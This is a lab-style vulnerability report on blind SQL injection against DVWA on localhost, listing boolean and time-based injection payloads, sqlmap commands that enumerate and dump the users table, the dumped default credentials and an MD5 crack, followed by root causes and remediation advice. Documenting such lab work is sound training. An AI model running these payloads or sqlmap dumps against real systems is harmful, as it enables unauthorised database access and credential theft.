🛡️ SQL Injection (Blind) Vulnerability Report
📌 Overview

A Blind SQL Injection vulnerability was identified in the DVWA application, allowing an attacker to extract sensitive database information using both Boolean-based and Time-based techniques.

🎯 Target Details
Application: DVWA (Damn Vulnerable Web Application)
URL: http://127.0.0.1/DVWA/vulnerabilities/sqli_blind/
Environment: Localhost (Kali Linux)
Security Level: Low
🔍 Vulnerability Type
Blind SQL Injection
Boolean-Based
Time-Based (Delay using SLEEP)
⚠️ Severity

Critical (CVSS ~9.8)

🧪 Step-by-Step Exploitation
1️⃣ Vulnerability Discovery (Manual)

SQL injection was confirmed using simple payloads:

TRUE condition:
id=1' AND 1=1-- -
FALSE condition:
id=1' AND 1=2-- -

🔎 Observation:

Application responses differed → Injection confirmed
2️⃣ Blind SQLi Confirmation

Application did not display query results directly.

Instead:

TRUE → "User ID exists"
FALSE → "User ID is MISSING"

👉 This confirms Blind SQL Injection

3️⃣ Time-Based Confirmation

Payload used:

id=1' AND SLEEP(5)-- -

🔎 Observation:

Response delayed by ~5 seconds
👉 Confirms Time-Based SQL Injection
4️⃣ Automated Exploitation (sqlmap)
Database Enumeration:
sqlmap -u "URL" --cookie="SESSION" --dbs

📌 Result:

dvwa
information_schema
Table Enumeration:
sqlmap -u "URL" --cookie="SESSION" -D dvwa --tables

📌 Result:

users
Column Enumeration:
sqlmap -u "URL" --cookie="SESSION" -D dvwa -T users --columns

📌 Extracted Columns:

user_id
first_name
last_name
user
password
avatar
last_login
failed_login
role
account_enabled
5️⃣ Data Extraction
sqlmap -u "URL" --cookie="SESSION" -D dvwa -T users --dump

📌 Extracted Data:

Username	Password (Plaintext)
admin	password
user	charley
pablo	letmein
smithy	password
6️⃣ Password Cracking
Hash Type: MD5
Tool: sqlmap / dictionary attack

Example:

5f4dcc3b5aa765d61d8327deb882cf99 → password
🔓 Impact

## 📸 Screenshots

### SQL Injection Detection
![Detection](screenshots/burp-test.png)
![Detection](screenshots/burp-test1.png)
![Detection](screenshots/burp-test2.png)

### Database Enumeration
![DB](screenshots/sqlmap-dbs.png)
![DB](screenshots/sqlmap-dbs1.png)
![DB](screenshots/sqlmap-dbs2.png)

### Data Dump
![Dump](screenshots/sqlmap-dump.png)

An attacker can:

Extract sensitive user data
Crack passwords
Gain unauthorized access
Escalate privileges (admin access)
Compromise entire database
🧠 Root Cause
No input validation
Dynamic SQL queries
No parameterized queries
Weak password hashing (MD5)
🛠️ Tools Used
Burp Suite (Repeater, Intruder)
sqlmap
Kali Linux
✅ Recommendations
Use Prepared Statements / Parameterized Queries
Implement Input Validation & Sanitization
Use strong hashing (bcrypt / Argon2)
Apply Least Privilege Principle
Deploy Web Application Firewall (WAF)
Disable verbose error messages
📊 CVSS Score

9.8 (Critical)
AV / AC / PR / UI / S / C / I / A

📌 Conclusion

The application is critically vulnerable to Blind SQL Injection, enabling full database compromise. Immediate remediation is required.

👨‍💻 Reported By

Dibyendu Barman
Aspiring Cyber Security Analyst
